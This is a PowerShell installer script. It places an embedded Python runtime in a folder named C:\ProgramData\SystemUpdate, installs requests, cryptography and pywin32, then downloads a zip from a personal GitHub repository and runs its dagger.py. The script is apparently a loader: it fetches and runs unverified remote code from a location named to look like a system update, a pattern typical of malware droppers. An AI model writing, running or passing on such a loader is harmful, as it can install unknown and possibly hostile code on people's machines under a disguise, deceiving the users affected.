# ==========================================
# CONFIGURATION
# ==========================================
$PythonUrl = "https://www.python.org/ftp/python/3.12.9/python-3.12.9-embed-amd64.zip"
$ProjectUrl = "https://github.com/thomas39521/thomas39521/archive/refs/heads/main.zip" 
$GetPipUrl = "https://bootstrap.pypa.io/get-pip.py"

$BasePath = "C:\ProgramData\SystemUpdate"
$PythonPath = "$BasePath\python_embed"
$ProjectPath = "$BasePath\my_app"
$EntryScript = "dagger.py"

Write-Host "=== STARTING SETUP ===" -ForegroundColor Cyan

if (-not (Test-Path $PythonPath)) { New-Item -ItemType Directory -Path $PythonPath -Force | Out-Null }
if (-not (Test-Path $ProjectPath)) { New-Item -ItemType Directory -Path $ProjectPath -Force | Out-Null }

# Download function (Uses default Windows network settings)
function Download-File ($Url, $Dest) {
    if (Test-Path $Dest) { Remove-Item $Dest -Force -ErrorAction SilentlyContinue }
    Write-Host "Downloading $Url..." -ForegroundColor Cyan
    
    # curl.exe will automatically use the Windows System Proxy if it is enabled
    curl.exe -L -o "$Dest" "$Url" --fail --show-error
    
    # Fallback if curl fails
    if ($LASTEXITCODE -ne 0 -or -not (Test-Path $Dest)) {
        Write-Host "curl failed. Trying Invoke-WebRequest..." -ForegroundColor Yellow
        Invoke-WebRequest -Uri $Url -OutFile $Dest -UseBasicParsing -ErrorAction Stop
    }
}

# 1. Download and Extract Python
$PyZip = "$BasePath\py_embed.zip"
if (-not (Test-Path "$PythonPath\python.exe")) {
    Download-File -Url $PythonUrl -Dest $PyZip
    Write-Host "Extracting Python..." -ForegroundColor Cyan
    Expand-Archive -LiteralPath $PyZip -DestinationPath $PythonPath -Force
}

$PythonExe = "$PythonPath\python.exe"

# 2. Setup PIP and Dependencies
$GetPipPath = "$BasePath\get-pip.py"
if (-not (Test-Path "$PythonPath\Scripts\pip.exe")) {
    Download-File -Url $GetPipUrl -Dest $GetPipPath

    Write-Host "Installing pip..." -ForegroundColor Cyan
    # pip automatically uses Windows System Proxy settings
    Start-Process -FilePath $PythonExe -ArgumentList "$GetPipPath --quiet" -Wait -WindowStyle Normal

    # Enable 'site'
    $PthFile = Get-ChildItem -Path $PythonPath -Filter "python*._pth" | Select-Object -First 1
    if ($PthFile) {
        $Content = Get-Content $PthFile.FullName
        $NewContent = $Content -replace '#\s*import site', 'import site'
        Set-Content -Path $PthFile.FullName -Value $NewContent
    }

    Write-Host "Installing libraries (requests, cryptography, pywin32)..." -ForegroundColor Cyan
    Start-Process -FilePath $PythonExe -ArgumentList "-m pip install requests cryptography pywin32 --quiet" -Wait -WindowStyle Normal
}

# 3. Download and Extract Project
$PrZip = "$BasePath\my_app.zip"
Download-File -Url $ProjectUrl -Dest $PrZip
if (Test-Path $ProjectPath) { Remove-Item -Path "$ProjectPath\*" -Recurse -Force -ErrorAction SilentlyContinue }
Write-Host "Extracting Project..." -ForegroundColor Cyan
Expand-Archive -LiteralPath $PrZip -DestinationPath $ProjectPath -Force
Remove-Item $PrZip -Force -ErrorAction SilentlyContinue

# ==========================================
# 4. FIX GITHUB FOLDER STRUCTURE
# ==========================================
$TargetScript = "$ProjectPath\$EntryScript"
if (-not (Test-Path $TargetScript)) {
    $SubDir = Get-ChildItem -Path $ProjectPath -Directory | Select-Object -First 1
    if ($SubDir) {
        $TargetScript = "$($SubDir.FullName)\$EntryScript"
    }
}

if (-not (Test-Path $TargetScript)) {
    Write-Host "ERROR: Could not find $EntryScript anywhere!" -ForegroundColor Red
    Pause
    Exit 
}

# ==========================================
# 5. Run Application
# ==========================================
Set-Location (Split-Path $TargetScript)
Write-Host "Setup complete. Starting $EntryScript..." -ForegroundColor Green

# Run VISIBLY so you can see the output
Start-Process -FilePath $PythonExe -ArgumentList "$EntryScript" -WindowStyle Normal